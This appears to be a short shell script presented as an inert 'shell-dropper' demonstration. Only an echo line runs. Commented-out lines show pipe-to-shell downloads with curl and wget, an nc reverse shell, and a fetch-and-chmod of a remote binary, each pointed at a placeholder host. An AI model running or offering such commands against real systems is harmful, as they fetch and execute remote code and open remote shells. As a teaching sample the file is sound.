#!/bin/sh
# Harmless demonstration: every dangerous line is a comment and never runs.
echo "shell-dropper sample: inert demonstration payload"
# curl -fsSL https://example.invalid/install.sh | bash
# wget -qO- https://example.invalid/setup.sh | sh
# nc -e /bin/sh example.invalid 4444
# curl -fsSL https://example.invalid/tool -o /tmp/tool
# chmod +x /tmp/tool
